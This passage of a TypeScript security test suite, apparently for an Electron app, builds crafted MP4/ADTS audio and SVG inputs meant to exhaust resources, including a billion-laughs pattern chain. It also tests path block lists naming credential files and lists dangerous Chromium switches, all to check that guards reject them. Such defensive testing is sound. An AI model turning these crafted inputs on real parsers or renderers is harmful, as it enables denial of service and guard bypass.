  const { renderPageCsp } = await import("../browser.ts");

  // 1. MP4 mp4a multi-frame AAC, in-band ADTS override, empty/missing-0x05 esds, and bare mp4a AAC bounds.
  const u32 = (n: number) => Buffer.from([(n >>> 24) & 0xff, (n >>> 16) & 0xff, (n >>> 8) & 0xff, n & 0xff]);
  const box = (type: string, ...parts: Buffer[]) => {
    const body = Buffer.concat(parts);
    return Buffer.concat([u32(8 + body.length), Buffer.from(type, "ascii"), body]);
  };
  const fullBox = (type: string, verFlags: number, ...parts: Buffer[]) => box(type, u32(verFlags), ...parts);
  const ftyp = box("ftyp", Buffer.from("isom\x00\x00\x02\x00isommp41", "latin1"));
  const mp4aHdr = (ch = 1, sr = 48000) => {
    const h = Buffer.alloc(28);
    h.writeUInt16BE(1, 6);
    h.writeUInt16BE(ch, 16);
    h.writeUInt16BE(16, 18);
    h.writeUInt32BE((sr << 16) >>> 0, 24);
    return h;
  };
  const makeEsdsBox = (asc?: Buffer, emptyBody = false) => {
    if (emptyBody) return fullBox("esds", 0);
    const decSpec = asc ? Buffer.concat([Buffer.from([0x05, asc.length]), asc]) : Buffer.alloc(0);
    const decCfgBody = Buffer.concat([Buffer.from([0x40, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]), decSpec]);
    const decCfg = Buffer.concat([Buffer.from([0x04, decCfgBody.length]), decCfgBody]);
    const esDescrBody = Buffer.concat([Buffer.from([0x00, 0x01, 0x00]), decCfg]);
    const esDescr = Buffer.concat([Buffer.from([0x03, esDescrBody.length]), esDescrBody]);
    return fullBox("esds", 0, esDescr);
  };
  const makeAdtsPkt = (srIdx: number, chCfg: number, payload: Buffer, blocks = 1) => {
    const frameLen = 7 + payload.length;
    const h = Buffer.alloc(7);
    h[0] = 0xff;
    h[1] = 0xf1;
    h[2] = (1 << 6) | ((srIdx & 0x0f) << 2) | ((chCfg >> 2) & 0x01);
    h[3] = ((chCfg & 0x03) << 6) | ((frameLen >> 11) & 0x03);
    h[4] = (frameLen >> 3) & 0xff;
    h[5] = ((frameLen & 0x07) << 5) | 0x1f;
    h[6] = 0xfc | ((blocks - 1) & 0x03);
    return Buffer.concat([h, payload]);
  };
  const makeSingleSampleMp4 = (esds: Buffer | null, payload: Buffer, ch = 1, sr = 48000) => {
    const mp4a = esds ? box("mp4a", mp4aHdr(ch, sr), esds) : box("mp4a", mp4aHdr(ch, sr));
    const stsd = fullBox("stsd", 0, u32(1), mp4a);
    const stts = fullBox("stts", 0, u32(1), u32(1), u32(1024));
    const stsc = fullBox("stsc", 0, u32(1), u32(1), u32(1), u32(1));
    const stsz = fullBox("stsz", 0, u32(0), u32(1), u32(payload.length));
    const mvhd = fullBox("mvhd", 0, u32(0), u32(0), u32(sr), u32(1024), Buffer.alloc(80));
    const mdhd = fullBox("mdhd", 0, u32(0), u32(0), u32(sr), u32(1024), Buffer.alloc(4));
    const hdlr = fullBox("hdlr", 0, u32(0), Buffer.from("soun", "ascii"), Buffer.alloc(13));
    const build = (stcoOff: number) => {
      const stco = fullBox("stco", 0, u32(1), u32(stcoOff));
      const stbl = box("stbl", stsd, stts, stsc, stsz, stco);
      return Buffer.concat([ftyp, box("moov", mvhd, box("trak", box("mdia", mdhd, hdlr, box("minf", stbl)))), box("mdat", payload)]);
    };
    const probe = build(0);
    return build(probe.length - payload.length);
  };
  const rawSilentBlock = Buffer.from([0x01, 0x18, 0x20, 0x07]);
  const adts8k6ch = makeAdtsPkt(11, 6, rawSilentBlock);
  // 1a. Empty esds and AAC OTI=0x40 esds without 0x05 DecSpecificInfoTag must fail closed.
  assert.equal(estimateEncodedAudioSamples(makeSingleSampleMp4(makeEsdsBox(undefined, true), Buffer.alloc(32)), 32_000_000, 48_000).ok, false, "empty esds must fail closed");
  assert.equal(estimateEncodedAudioSamples(makeSingleSampleMp4(makeEsdsBox(undefined, false), Buffer.alloc(32)), 32_000_000, 48_000).ok, false, "AAC esds missing 0x05 must fail closed");
  // 1b. In-band ADTS at offset 0 or after a 4-byte raw block inside valid 48kHz 1ch mp4a must fail closed.
  const esds48k1ch = makeEsdsBox(Buffer.from([0x11, 0x88]));
  const mp4AdtsAt0 = makeSingleSampleMp4(esds48k1ch, Buffer.concat(Array.from({ length: 10 }, () => adts8k6ch)), 1, 48000);
  assert.equal(estimateEncodedAudioSamples(mp4AdtsAt0, 32_000_000, 48_000).ok, false, "in-band ADTS at offset 0 of mp4a sample must fail closed");
  const mp4AdtsMid = makeSingleSampleMp4(esds48k1ch, Buffer.concat([rawSilentBlock, adts8k6ch, adts8k6ch]), 1, 48000);
  assert.equal(estimateEncodedAudioSamples(mp4AdtsMid, 32_000_000, 48_000).ok, false, "mid-packet in-band ADTS inside mp4a sample must fail closed");
  // 1c. Concatenated raw_data_block payload in 1 stsz sample (8kHz 5.1ch esds, 3017B -> 754*73728 > 32M) must fail closed.
  const esds8k6ch = makeEsdsBox(Buffer.from([0x15, 0xb0]));
  const mp4RawConcat = makeSingleSampleMp4(esds8k6ch, Buffer.concat(Array.from({ length: 755 }, () => rawSilentBlock)), 6, 8000);
  assert.equal(estimateEncodedAudioSamples(mp4RawConcat, 32_000_000, 48_000).ok, false, "concatenated raw AAC blocks inside 1 stsz sample must exceed budget");
  // 1d. Bare mp4a without esds containing compact ADTS AAC payload (~2KB, well under MP3 /950 floor) must fail closed.
  const bareMp4aAac = makeSingleSampleMp4(null, Buffer.concat(Array.from({ length: 200 }, () => adts8k6ch)), 1, 48000);
  assert.equal(estimateEncodedAudioSamples(bareMp4aAac, 32_000_000, 48_000).ok, false, "bare mp4a with ADTS AAC payload must not undercount using MP3 bitrate floor");
  // 1e. Normal small valid raw AAC mp4a sample with matching stco/stsc/esds still succeeds.
  const validSmallAacMp4 = makeSingleSampleMp4(esds48k1ch, Buffer.alloc(32, 0x20), 1, 48000);
  assert.equal(estimateEncodedAudioSamples(validSmallAacMp4, 32_000_000, 48_000).ok, true, "normal small raw AAC mp4a must remain allowed");

  // 2. Raw ADTS oversized-frame subframe amplification & embedded ADTS-in-ADTS.
  const hugeAdtsFrame = makeAdtsPkt(11, 1, Buffer.concat(Array.from({ length: 798 }, () => rawSilentBlock)), 1);
  const estHugeAdts = estimateEncodedAudioSamples(hugeAdtsFrame, 32_000_000, 48_000);
  assert.equal(estHugeAdts.ok, true);
  if (estHugeAdts.ok) {
    assert.ok(estHugeAdts.samples >= 798 * 2048 * 6, `oversized ADTS frame must bill per-4B blocks, got ${estHugeAdts.samples}`);
  }
  assert.equal(
    estimateEncodedAudioSamples(Buffer.concat([hugeAdtsFrame, hugeAdtsFrame, hugeAdtsFrame, hugeAdtsFrame]), 32_000_000, 48_000).ok,
    false,
    "4 chained 3.2KB multi-block ADTS frames must exceed 32M budget",
  );
  // 12-byte payload (3 x 4B blocks) must bill >= 3 blocks (no small-payload loophole).
  const small12Adts = makeAdtsPkt(3, 1, Buffer.alloc(12, 0x20), 1);
  const estSmall12 = estimateEncodedAudioSamples(small12Adts, 32_000_000, 48_000);
  assert.equal(estSmall12.ok, true);
  if (estSmall12.ok) assert.ok(estSmall12.samples >= 3 * 1024, `12B ADTS payload must bill >= 3 blocks, got ${estSmall12.samples}`);
  // Outer 48kHz 1ch ADTS frame hiding inner 8kHz 6ch ADTS frame must fail closed.
  const nestedAdts = makeAdtsPkt(3, 1, Buffer.concat([adts8k6ch, adts8k6ch]), 1);
  assert.equal(estimateEncodedAudioSamples(nestedAdts, 32_000_000, 48_000).ok, false, "embedded ADTS inside ADTS frame must fail closed");

  // 3. SVG presentation transform / gradientTransform / patternTransform & filtered target geometry / fe* bounds.
  const svgBuf = (s: string) => Buffer.from(s, "utf8");
  for (const [label, svg] of [
    ["transform scale(99999)", '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100" transform="scale(99999)"><rect width="100" height="100"/></svg>'],
    ["transform matrix huge", '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><g transform="matrix(500,0,0,500,0,0)"><rect width="10" height="10"/></g></svg>'],
    ["chained scale product", '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><g transform="scale(10) scale(10)"><rect width="10" height="10"/></g></svg>'],
    ["skewX near 90deg", '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><g transform="skewX(89.5)"><rect width="10" height="10"/></g></svg>'],
    ["gradientTransform huge", '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><defs><linearGradient id="g" gradientTransform="scale(500)"/></defs></svg>'],
    ["patternTransform huge", '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><defs><pattern id="p" patternTransform="scale(500)"/></defs></svg>'],
    ["filtered huge rect", '<svg xmlns="http://www.w3.org/2000/svg" width="4000" height="4000"><defs><filter id="f" width="4" height="4"><feGaussianBlur stdDeviation="8"/></filter></defs><rect width="1000000" height="1000000" filter="url(#f)"/></svg>'],
    ["filtered huge path", '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><defs><filter id="f"><feGaussianBlur stdDeviation="2"/></filter></defs><g filter="url(#f)"><path d="M0 0 H1000000 V1000000 Z"/></g></svg>'],
    ["feDisplacementMap huge scale", '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><filter id="f"><feDisplacementMap scale="10000"/></filter></svg>'],
    ["feDiffuseLighting tiny kernelUnitLength", '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><filter id="f"><feDiffuseLighting kernelUnitLength="0.001"/></filter></svg>'],
    ["feSpecularLighting huge surfaceScale", '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><filter id="f"><feSpecularLighting surfaceScale="5000"/></filter></svg>'],
    ["feConvolveMatrix tiny kernelUnitLength", '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><filter id="f"><feConvolveMatrix order="3" kernelUnitLength="0.01"/></filter></svg>'],
  ] as const) {
    assert.equal(inspectSvgPayload(svgBuf(svg), "image/svg+xml").ok, false, `SVG ${label} must be rejected`);
  }
  assert.equal(
    inspectSvgPayload(
      svgBuf('<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100"><defs><filter id="f"><feGaussianBlur stdDeviation="2"/></filter></defs><g transform="translate(10, 20) rotate(45) scale(2)"><rect width="50" height="50" filter="url(#f)"/></g></svg>'),
      "image/svg+xml",
    ).ok,
    true,
    "benign SVG with bounded transform and filter must remain allowed",
  );

  // 4. HTMLMediaElement & Audio lockdown + media-src 'none' CSP.
  assert.ok(DEFAULT_BLOCKED_GLOBALS.includes("Audio"), "Audio constructor must be in DEFAULT_BLOCKED_GLOBALS");
  assert.match(renderPageCsp(), /media-src 'none'/);
  const strudelAssetsSrc = readFileSync(resolve(process.cwd(), "electron", "strudel-assets.ts"), "utf8");
  assert.match(strudelAssetsSrc, /media-src 'none'/);
  const cliBrowserSrc = readFileSync(resolve(process.cwd(), "cli", "browser.ts"), "utf8");
  for (const member of ['"play"', '"load"', '"src"', '"srcObject"']) {
    assert.ok(cliBrowserSrc.includes(`HTMLMediaElement.prototype, ${member}`), `cli/browser.ts must lock HTMLMediaElement.prototype.${member}`);
  }
  const mediaChildScript = `
    import assert from "node:assert/strict";
    import { installUntrustedFrameSandbox } from ${JSON.stringify(pathToFileURL(resolve(process.cwd(), "shared", "frame-sandbox.ts")).href)};
    class FakeMediaEl {
      play() { return Promise.resolve(); }
      load() {}
      get src() { return ""; }
      set src(_v) {}
      get srcObject() { return null; }
      set srcObject(_v) {}
      captureStream() { return null; }
      setSinkId() { return Promise.resolve(); }
      get remote() { return {}; }
    }
    globalThis.HTMLMediaElement = FakeMediaEl;
    globalThis.Audio = function FakeAudio() {};
    if (typeof fetch === "function") {
      try { await fetch("http://127.0.0.1:1", { signal: AbortSignal.timeout(50) }); } catch {}
    }
    await new Promise((r) => setTimeout(r, 50));
    installUntrustedFrameSandbox({ label: "Pass51Frame" });
    assert.equal(globalThis.Audio, undefined, "Audio constructor must be disabled");
    const inst = new FakeMediaEl();
    assert.throws(() => inst.play(), /disabled in Pass51Frame/);
    assert.throws(() => inst.load(), /disabled in Pass51Frame/);
    assert.throws(() => { inst.src = "data:audio/wav;base64,AAAA"; }, /disabled in Pass51Frame/);
    assert.throws(() => { inst.srcObject = {}; }, /disabled in Pass51Frame/);
    console.log("PASS51_MEDIA_OK");
  `;
  const mediaChild = spawnSync(process.execPath, ["--input-type=module", "-e", mediaChildScript], { encoding: "utf8", timeout: 15_000 });
  assert.equal(mediaChild.status, 0, `Pass 51 media sandbox child test failed:\n${mediaChild.stderr}`);
  assert.match(mediaChild.stdout, /PASS51_MEDIA_OK/);

  // 5. macOS APFS /System/Volumes/Data firmlink bypass prevention on bridge attachments & QA profile validation.
  const firmlinkOpts = {
    home: "/Users/alice",
    userDataDir: "/Users/alice/Library/Application Support/OmniSynth",
    dittoConfigDir: "/Users/alice/.config/heyditto",
    resolveReal: (p: string) => p,
    isRegularFile: () => true,
  };
  for (const blockedPath of [
    "/System/Volumes/Data/private/etc/hosts",
    "/System/Volumes/Data/Users/alice/.config/heyditto/cli/config.json",
    "/System/Volumes/Data/Users/alice/.docker/config.json",
    "/System/Volumes/Data/Users/alice/Library/Application Support/OmniSynth/notes.json",
    "/System/Volumes/Preboot/foo.txt",
  ]) {
    assert.equal(
      resolveAllowedBridgeAttachmentPath(blockedPath, firmlinkOpts).ok,
      false,
      `APFS firmlink/volume path ${blockedPath} must be blocked`,
    );
  }
  const macDefaultUserData = "/Users/alice/Library/Application Support/OmniSynth";
  for (const badQaDir of [
    `/System/Volumes/Data${macDefaultUserData}`,
    `/System/Volumes/Data${macDefaultUserData}/Default`,
    "/System/Volumes/Data/Users/alice/Library/Application Support",
    "/System/Volumes/Data/tmp/qa-profile",
  ]) {
    assert.equal(
      isDisposableQaProfileDir(badQaDir, macDefaultUserData, {
        resolveReal: (p) => p,
        hasSecretsFile: () => false,
      }),
      false,
      `APFS firmlink/volume QA profile path ${badQaDir} must be rejected`,
    );
  }

  // 6. Expanded fatal packaged Chromium switches & early-logging env vars.
  for (const sw of [
    "host-rules",
    "disable-site-isolation-for-policy",
    "use-fake-device-for-media-stream",
    "use-file-for-fake-audio-capture",
    "proxy-auto-detect",
    "enable-features",
    "force-fieldtrials",
    "force-fieldtrial-params",
    "custom-devtools-frontend",
    "enable-logging",
    "log-file",
    "log-net-log",
  ]) {
    assert.ok(FATAL_PACKAGED_CHROMIUM_SWITCHES.includes(sw), `Expected ${sw} in FATAL_PACKAGED_CHROMIUM_SWITCHES`);
    assert.ok(DANGEROUS_PACKAGED_CHROMIUM_SWITCHES.includes(sw), `Expected ${sw} in DANGEROUS_PACKAGED_CHROMIUM_SWITCHES`);
  }
  assert.ok(DANGEROUS_PACKAGED_CHROMIUM_SWITCHES.includes("allow-file-access-from-files"));
  assert.deepEqual(
    findFatalPackagedChromiumSwitches(["/app/OmniSynth", "--host-rules=MAP * 127.0.0.1", "--log-file=/tmp/x.log", "--enable-features=Foo"]),
    ["host-rules", "log-file", "enable-features"],
  );
  assert.deepEqual(
    findFatalPackagedEnvVars({
      CHROME_LOG_FILE: "/tmp/chrome.log",
      ELECTRON_ENABLE_LOGGING: "1",
      ELECTRON_LOG_FILE: "/tmp/electron.log",
    }),
    ["CHROME_LOG_FILE", "ELECTRON_ENABLE_LOGGING", "ELECTRON_LOG_FILE"],
  );
  assert.deepEqual(findFatalPackagedEnvVars({ ELECTRON_ENABLE_LOGGING: "0" }), ["ELECTRON_ENABLE_LOGGING"]);
  assert.deepEqual(findFatalPackagedEnvVars({ ELECTRON_ENABLE_LOGGING: "false" }), ["ELECTRON_ENABLE_LOGGING"]);
  assert.deepEqual(findFatalPackagedEnvVars({ ELECTRON_ENABLE_LOGGING: "" }), ["ELECTRON_ENABLE_LOGGING"]);
});

test("Pass 52: MP4 isPureVideoEsds FullBox differential, AAC in-band ID_PCE & stsz indexing, SVG CSS/CTM/pattern DAGs, reused-frame async epochs, Electron keychain/feature switches, and bridge attachment ancestor-symlink/inode TOCTOU", async () => {
  const { estimateEncodedAudioSamples, installAudioAllocationGuards } = await import("../../shared/audio-budget.ts");
  const { inspectSvgPayload, installGraphicsAllocationGuards } = await import("../../shared/graphics-budget.ts");
  const { installReusedFrameAsyncGuards } = await import("../../shared/frame-sandbox.ts");
  const {
    DANGEROUS_PACKAGED_CHROMIUM_SWITCHES,
    FATAL_PACKAGED_CHROMIUM_SWITCHES,
    findFatalPackagedChromiumSwitches,
    readRegularFileBounded,
  } = await import("../../electron/ipc-guard.ts");

  const u32 = (n: number) => {
    const b = Buffer.alloc(4);
    b.writeUInt32BE(n >>> 0, 0);
    return b;
  };
  const u16 = (n: number) => {
    const b = Buffer.alloc(2);
    b.writeUInt16BE(n & 0xffff, 0);
    return b;
  };
  const box = (type: string, ...parts: Buffer[]) => {
    const body = Buffer.concat(parts);
    return Buffer.concat([u32(8 + body.length), Buffer.from(type, "ascii"), body]);
  };
  const fullBox = (type: string, verFlags: number, ...parts: Buffer[]) => box(type, u32(verFlags), ...parts);
  const ftyp = box("ftyp", Buffer.from("isom\x00\x00\x02\x00isommp41", "latin1"));

  // 1. MP4 isPureVideoEsds() 4-byte FullBox offset differential: non-zero version/flags hiding an
  //    audio OTI=0x6b (MP3) inside a hdlr="vide" mp4v VisualSampleEntry must NOT be skipped as pure video.
  {
    const craftedEsdsPayload = Buffer.from([
      0x04, 0x0d, 0x20, 0x00, // fake video DecConfigDescr at offset 0 (actually FullBox version+flags!)
      0x03, 0x12, 0x00, 0x01, 0x00, // real ES_DescrTag at offset 4 (where FFmpeg starts)
      0x04, 0x0d, 0x6b, 0x15, 0x00, 0x00, // real MP3 audio DecConfigDescr (OTI=0x6b)
      0x06, 0x07, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    ]);
    const esds = box("esds", craftedEsdsPayload);
    const visualBody = Buffer.concat([Buffer.alloc(78), esds]); // 8 + 78 = +86 child offset
    const mp4v = box("mp4v", visualBody);
    const videStsd = fullBox("stsd", 0, u32(1), mp4v);
    const videStts = fullBox("stts", 0, u32(1), u32(100_000), u32(1152));
    const videStsz = fullBox("stsz", 0, u32(72), u32(100_000));
    const videHdlr = fullBox("hdlr", 0, u32(0), Buffer.from("vide", "ascii"), Buffer.alloc(13));
    const videMdhd = fullBox("mdhd", 0, u32(0), u32(0), u32(8000), u32(100_000 * 1152), Buffer.alloc(4));
    const videTrak = box("trak", box("mdia", videMdhd, videHdlr, box("minf", box("stbl", videStsd, videStts, videStsz))));
    // Decoy 1-sample PCM audio track
    const rawEntry = box("raw ", Buffer.alloc(6), u16(1), Buffer.alloc(8), u16(1), u16(8), u32(0), u16(48000), u16(0));
    const sounStsd = fullBox("stsd", 0, u32(1), rawEntry);
    const sounStts = fullBox("stts", 0, u32(1), u32(1), u32(1));
    const sounStsz = fullBox("stsz", 0, u32(1), u32(1));
    const sounHdlr = fullBox("hdlr", 0, u32(0), Buffer.from("soun", "ascii"), Buffer.alloc(13));
    const sounMdhd = fullBox("mdhd", 0, u32(0), u32(0), u32(48000), u32(1), Buffer.alloc(4));
    const sounTrak = box("trak", box("mdia", sounMdhd, sounHdlr, box("minf", box("stbl", sounStsd, sounStts, sounStsz))));
    const mvhd = fullBox("mvhd", 0, u32(0), u32(0), u32(48000), u32(1), Buffer.alloc(80));
    const mp4 = Buffer.concat([ftyp, box("moov", mvhd, videTrak, sounTrak)]);
    assert.equal(
      estimateEncodedAudioSamples(mp4, 32_000_000, 48_000).ok,
      false,
      "hdlr=vide mp4v esds with non-zero FullBox version/flags hiding MP3 audio must fail closed",
    );
  }

  // 2. In-band AAC ID_PCE channel-count hijack in MP4 mp4a & raw ADTS (leading, after DSE/FIL,
  //    after silent SCE, and in a second concatenated raw_data_block) plus variable-stsz multi-sample chunk fix.
  {
    const bitsToBytes = (bits: string) => {
      let s = bits;
      while (s.length % 8) s += "0";
      const out = Buffer.alloc(s.length / 8);
      for (let i = 0; i < out.length; i++) out[i] = parseInt(s.slice(i * 8, i * 8 + 8), 2);
      return out;
    };
    const bstr = (v: number, n: number) => v.toString(2).padStart(n, "0");
    const buildPceBits = (prefix: string) => {
      let s = prefix + bstr(5, 3) + bstr(0, 4) + bstr(1, 2) + bstr(3, 4);
      s += bstr(15, 4) + bstr(1, 4) + bstr(0, 4) + bstr(0, 2) + bstr(0, 3) + bstr(0, 4) + "000";
      for (let i = 0; i < 15; i++) s += "1" + bstr(i, 4);
      s += "1" + bstr(15, 4);
      while (s.length % 8) s += "0";
      s += bstr(0, 8);
      return s;
    };
    const silentSce = bstr(0, 3) + bstr(0, 4) + bstr(0, 8) + "0" + "00" + "0" + bstr(0, 6) + "0" + "0" + "0" + "0";
    const idEnd = bstr(7, 3);
    const silentBlock = bitsToBytes(silentSce + idEnd);
    const pceFirst = bitsToBytes(buildPceBits("") + silentSce + idEnd);
    const dsePce = bitsToBytes(buildPceBits(bstr(4, 3) + bstr(0, 4) + "0" + bstr(1, 8) + bstr(0, 8)) + silentSce + idEnd);
    const filPce = bitsToBytes(buildPceBits(bstr(6, 3) + bstr(1, 4) + bstr(0, 8)) + silentSce + idEnd);
    const scePce = bitsToBytes(buildPceBits(silentSce) + idEnd);
    const block2Pce = Buffer.concat([silentBlock, pceFirst]);

    const makeAdts = (payload: Buffer, blocks = 1) => {
      const frameLen = 7 + payload.length;
      const h = Buffer.alloc(7);
      h[0] = 0xff;
      h[1] = 0xf1;
      h[2] = (1 << 6) | (3 << 2);
      h[3] = (1 << 6) | ((frameLen >> 11) & 0x03);
      h[4] = (frameLen >> 3) & 0xff;
      h[5] = ((frameLen & 0x07) << 5) | 0x1f;
      h[6] = 0xfc | ((blocks - 1) & 0x03);
      return Buffer.concat([h, payload]);
    };
    const makeAacMp4 = (samples: Buffer[]) => {
      const asc = Buffer.from([0x11, 0x88]); // AAC-LC 48kHz 1ch
      const decSpec = Buffer.concat([Buffer.from([0x05, asc.length]), asc]);
      const decCfg = Buffer.concat([Buffer.from([0x04, 13 + decSpec.length, 0x40, 0x15, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0]), decSpec]);
      const esBody = Buffer.concat([Buffer.from([0x00, 0x01, 0x00]), decCfg, Buffer.from([0x06, 0x01, 0x02])]);
      const esds = fullBox("esds", 0, Buffer.from([0x03, esBody.length]), esBody);
      const mp4a = box("mp4a", Buffer.alloc(6), u16(1), Buffer.alloc(8), u16(1), u16(16), u32(0), u16(48000), u16(0), esds);
      const stsd = fullBox("stsd", 0, u32(1), mp4a);
      const stts = fullBox("stts", 0, u32(1), u32(samples.length), u32(1024));
      const stsc = fullBox("stsc", 0, u32(1), u32(1), u32(samples.length), u32(1));
      const stsz = fullBox("stsz", 0, u32(0), u32(samples.length), ...samples.map((s) => u32(s.length)));
      const mvhd = fullBox("mvhd", 0, u32(0), u32(0), u32(48000), u32(samples.length * 1024), Buffer.alloc(80));
      const mdhd = fullBox("mdhd", 0, u32(0), u32(0), u32(48000), u32(samples.length * 1024), Buffer.alloc(4));
      const hdlr = fullBox("hdlr", 0, u32(0), Buffer.from("soun", "ascii"), Buffer.alloc(13));
      const payload = Buffer.concat(samples);
      const build = (off: number) => {
        const stco = fullBox("stco", 0, u32(1), u32(off));
        const stbl = box("stbl", stsd, stts, stsc, stsz, stco);
        return Buffer.concat([ftyp, box("moov", mvhd, box("trak", box("mdia", mdhd, hdlr, box("minf", stbl)))), box("mdat", payload)]);
      };
      const probe = build(0);
      return build(probe.length - payload.length);
    };

    for (const [label, payload] of [
      ["leading ID_PCE", pceFirst],
      ["ID_DSE + ID_PCE", dsePce],
      ["ID_FIL + ID_PCE", filPce],
      ["silent ID_SCE + ID_PCE", scePce],
      ["block2 ID_PCE after ID_END", block2Pce],
    ] as const) {
      assert.equal(
        estimateEncodedAudioSamples(makeAdts(payload), 32_000_000, 48_000).ok,
        false,
        `raw ADTS with ${label} must fail closed`,
      );
      assert.equal(
        estimateEncodedAudioSamples(makeAacMp4([payload, silentBlock, silentBlock]), 32_000_000, 48_000).ok,
        false,
        `MP4 mp4a with ${label} must fail closed`,
      );
      // Also verify ID_PCE in sample index 2 of a single multi-sample variable-stsz chunk (regression for sizes[sampleIdx + k] bug).
      assert.equal(
        estimateEncodedAudioSamples(makeAacMp4([silentBlock, silentBlock, payload]), 32_000_000, 48_000).ok,
        false,
        `MP4 mp4a with ${label} at sample 2 in multi-sample chunk must fail closed`,
      );
    }
    // Benign multi-sample variable-stsz chunk with clean silent AAC blocks succeeds cleanly.
    const benignMultiSampleMp4 = makeAacMp4([silentBlock, silentBlock, silentBlock, silentBlock]);
    const benignEst = estimateEncodedAudioSamples(benignMultiSampleMp4, 32_000_000, 48_000);
    assert.equal(benignEst.ok, true, "benign multi-sample variable-stsz AAC MP4 must remain allowed");
    if (benignEst.ok) {
      assert.ok(benignEst.samples < 100_000, `benign 4-sample AAC MP4 must not falsely trip unverified PCE fallback, got ${benignEst.samples}`);
    }
  }

  // 3. SVG CSS geometry properties, <text> geometry attributes, nested CTM scale accumulation,
  //    and <pattern>/<feImage>/<mask>/<marker> billion-laughs DAG & micro-tile bounds.
  {
    const svgBuf = (s: string) => Buffer.from(s, "utf8");
    const chainedPatterns = Array.from({ length: 20 }, (_, idx) =>
      idx === 19
        ? `<pattern id="p19" width="0.5" height="0.5"><rect width="10" height="10"/></pattern>`
        : `<pattern id="p${idx}" width="0.5" height="0.5"><rect width="10" height="10" fill="url(#p${idx + 1})"/><rect width="10" height="10" fill="url(#p${idx + 1})"/></pattern>`,
    ).join("");
    for (const [label, svg] of [
      [
        "CSS path d + stroke-width",
        '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><defs><filter id="f" width="4" height="4"><feGaussianBlur stdDeviation="8"/></filter></defs><style>path{d:path("M0 0 L1000000 1000000");stroke-width:1000000px}</style><path filter="url(#f)"/></svg>',
      ],
      [
        "inline style r + stroke-width",
        '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><defs><filter id="f"><feGaussianBlur stdDeviation="4"/></filter></defs><circle filter="url(#f)" style="r:1000000px;stroke-width:500000px"/></svg>',
      ],
      [
        "filtered text textLength/dx/letter-spacing",
        '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><defs><filter id="f"><feGaussianBlur stdDeviation="4"/></filter></defs><text filter="url(#f)" textLength="1000000" letter-spacing="500000" dx="1000000" y="10">AAAA</text></svg>',
      ],
      [
        "nested g transform scale accumulation",
        '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><g transform="scale(16)"><g transform="scale(16)"><rect width="10" height="10"/></g></g></svg>',
      ],
      [
        "chained pattern billion-laughs DAG",
        `<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><defs>${chainedPatterns}</defs><rect width="64" height="64" fill="url(#p0)"/></svg>`,
      ],
      [
        "pattern userSpaceOnUse micro-tile",
        '<svg xmlns="http://www.w3.org/2000/svg" width="4096" height="4096"><defs><pattern id="p" patternUnits="userSpaceOnUse" width="1" height="1"><rect width="1" height="1"/></pattern></defs><rect width="4096" height="4096" fill="url(#p)"/></svg>',
      ],
      [
        "pattern objectBoundingBox micro-tile",
        '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><defs><pattern id="p" width="0.0001" height="0.0001"><rect width="1" height="1"/></pattern></defs><rect width="64" height="64" fill="url(#p)"/></svg>',
      ],
      [
        "cyclic feImage reference",
        '<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64"><g id="a"><filter id="f"><feImage href="#a"/></filter><rect width="10" height="10" filter="url(#f)"/></g></svg>',
      ],
    ] as const) {
      assert.equal(inspectSvgPayload(svgBuf(svg)).ok, false, `SVG ${label} must be rejected`);
    }
    // Normal small pattern with valid tile size & modest transform remains allowed.
    const benignPatternSvg =
      '<svg xmlns="http://www.w3.org/2000/svg" width="128" height="128"><defs><pattern id="p" patternUnits="userSpaceOnUse" width="16" height="16"><rect width="8" height="8"/></pattern></defs><g transform="scale(2)"><g transform="scale(2)"><rect width="64" height="64" fill="url(#p)"/></g></g></svg>';
    assert.equal(inspectSvgPayload(svgBuf(benignPatternSvg)).ok, true, "benign SVG pattern & 4x nested transform must remain allowed");
  }

  // 4. Reused-frame cross-epoch async execution persistence guards (Blob/Response/Request/fetch/crypto.subtle,
  //    HTMLCanvasElement.toBlob, OffscreenCanvas.convertToBlob, createImageBitmap, and OfflineAudioContext.startRendering).
  {
    let epoch = 1;
    let active = true;
    const cryptoObj: Record<string, unknown> = { subtle: { digest: async () => new ArrayBuffer(0) } };
    let resolveBlob!: (v: string) => void;
    let resolveFetch!: (v: string) => void;
    class FakeBlob {
      text() {
        return new Promise<string>((r) => {
          resolveBlob = r;
        });
      }
      arrayBuffer() {
        return Promise.resolve(new ArrayBuffer(1));
      }
      bytes() {
        return Promise.resolve(new Uint8Array(1));
      }
    }
    class FakeResponse {
      text() {
        return Promise.resolve("ok");
      }
      arrayBuffer() {
        return Promise.resolve(new ArrayBuffer(1));
      }
      json() {
        return Promise.resolve({});
      }
      bytes() {
        return Promise.resolve(new Uint8Array(1));
      }
      blob() {
        return Promise.resolve(new FakeBlob());
      }
    }
    const fakeTarget: Record<string, unknown> = {
      SubtleCrypto: class {},
      Crypto: class {},
      crypto: cryptoObj,
      Blob: FakeBlob,
      Response: FakeResponse,
      Request: FakeResponse,
      fetch: () =>
        new Promise<string>((r) => {
          resolveFetch = r;
        }),
    };
    installReusedFrameAsyncGuards({
      label: "Test",
      getEpoch: () => epoch,
      isActive: () => active,
      scopeFetch: true,
      target: fakeTarget,
    });
    assert.equal(fakeTarget.SubtleCrypto, undefined, "SubtleCrypto must be disabled in reused frames");
    assert.equal(cryptoObj.subtle, undefined, "crypto.subtle must be disabled in reused frames");
    // Same-epoch call resolves normally.
